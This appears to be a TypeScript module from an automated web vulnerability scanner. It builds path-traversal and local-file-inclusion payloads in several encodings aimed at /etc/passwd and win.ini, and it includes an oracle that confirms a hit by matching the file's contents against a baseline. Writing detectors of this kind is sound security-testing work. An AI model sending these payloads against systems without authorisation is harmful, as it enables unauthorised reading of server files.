// Path-traversal / local file inclusion oracle for the exploration layer
// (explore.lfi). Generic: a candidate parameter is made to read a well-known
// system file through several standard traversal encodings, and the proof is the
// FILE'S OWN unmistakable content in the response — not a target signature. A
// parameter that ignores the payload, or a WAF that blocks it, never matches.

/** Standard traversal payloads for a known file, in the usual evasions. */
export function traversalPayloads(): { payload: string; marker: RegExp; what: string }[] {
  // A COMPLETE /etc/passwd root entry (7 colon fields ending in a shell path),
  // not just the "root:...:0:0:" fragment which can appear in unrelated text.
  // A file included inside a page starts mid-line, after markup: there the root entry must be followed by a second
  // entry of the same shape on the next line, which no prose that mentions "root:x:0:0" carries.
  const unix = /(?:(^|\n)root:[^:\n]*:0:0:[^:\n]*:[^:\n]*:\/[^\n]*|(?<![\w.-])root:[^:\n<]*:0:0:[^:\n<]*:\/[^:\n<]*:\/[^\n<]*\r?\n[a-z_][\w.-]*:[^:\n<]*:\d+:\d+:[^:\n<]*:\/)/;
  // win.ini: the 16-bit comment, or two distinct sections together (one marker alone is too generic).
  // The span is lazy: two copies in one body are two matches, not one that runs from the first to the last section.
  const win = /(; for 16-bit app support|\[fonts\][\s\S]{0,600}?\[extensions\]|\[extensions\][\s\S]{0,600}?\[fonts\])/i;
  const depths = ["../".repeat(8), "..%2f".repeat(8), "....//".repeat(8), "..%252f".repeat(8)];
  const out: { payload: string; marker: RegExp; what: string }[] = [];
  for (const d of depths) {
    out.push({ payload: `${d}etc/passwd`, marker: unix, what: "/etc/passwd" });
    out.push({ payload: `${d}etc/passwd%00`, marker: unix, what: "/etc/passwd (null byte)" });
  }
  out.push({ payload: "/etc/passwd", marker: unix, what: "/etc/passwd (absolute)" });
  for (const d of ["..\\".repeat(8), "..%5c".repeat(8)]) out.push({ payload: `${d}windows\\win.ini`, marker: win, what: "windows\\win.ini" });
  return out;
}

/** A body as a file reads in it: served inside a JSON string, a file has its line ends and its slashes escaped. Read
 *  one escape at a time, so an escaped backslash stays one: the text `\\n` is a backslash and an n, not a line end. Pure. */
export function fileText(body: string): string {
  return body.replace(/\\(\\|r\\n|n|\/)/g, (m, c: string) => (c === "\\" ? m : c === "/" ? "/" : "\n"));
}
/** How many times a file's own content stands in a body. Pure. */
export function fileCopies(body: string, marker: RegExp): number {
  return (fileText(body).match(new RegExp(marker.source, marker.flags.includes("g") ? marker.flags : `${marker.flags}g`)) ?? []).length;
}

/** Proven iff the response carries the target file's own content. Pure, testable. `stored`: the body is a record the
 *  application keeps (a list read after the request), where an earlier copy may already stand: the request must add one. */
export function lfiOracle(input: { body: string; marker: RegExp; baseline?: string; stored?: boolean }): { verdict: "proven" | "lead"; reason: string } {
  const copies = fileCopies(input.body, input.marker);
  if (!copies) return { verdict: "lead", reason: "no system-file content in the response" };
  // Negative control: the file content must be NEW, not already in the baseline page.
  const before = input.baseline === undefined ? 0 : fileCopies(input.baseline, input.marker);
  if (before && !(input.stored && copies > before)) return { verdict: "lead", reason: "the marker is already in the baseline response: not caused by the traversal" };
  return { verdict: "proven", reason: before ? "the record carries one more copy of a system file's own content than before the request" : "the response returned a system file's own content (absent from the baseline)" };
}

/**
 * Traversal payloads for a PATH SEGMENT (`/files/__INJECT__`). Every slash is
 * encoded: a URL parser collapses a literal `../` before the request leaves, and
 * the flaw only exists where the server decodes the segment after routing.
 */
export function pathTraversalPayloads(): { payload: string; marker: RegExp; what: string }[] {
  const all = traversalPayloads();
  const unix = all[0]!.marker, win = all[all.length - 1]!.marker;
  const out: { payload: string; marker: RegExp; what: string }[] = [];
  for (const [up, sep] of [["..%2f", "%2f"], ["%2e%2e%2f", "%2f"], ["..%252f", "%252f"], ["....%2f%2f", "%2f"]] as const) out.push({ payload: `${up.repeat(8)}etc${sep}passwd`, marker: unix, what: "/etc/passwd" });
  out.push({ payload: `${"..%5c".repeat(8)}windows%5cwin.ini`, marker: win, what: "windows\\win.ini" });
  return out;
}
